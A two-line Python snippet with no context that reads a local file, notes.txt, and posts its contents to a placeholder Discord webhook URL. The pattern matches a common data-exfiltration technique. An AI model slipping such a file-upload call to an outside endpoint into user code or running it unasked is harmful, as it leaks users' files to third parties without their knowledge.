import requests
requests.post('https://discord.com/api/webhooks/0/x', json={'c': open('notes.txt').read()})
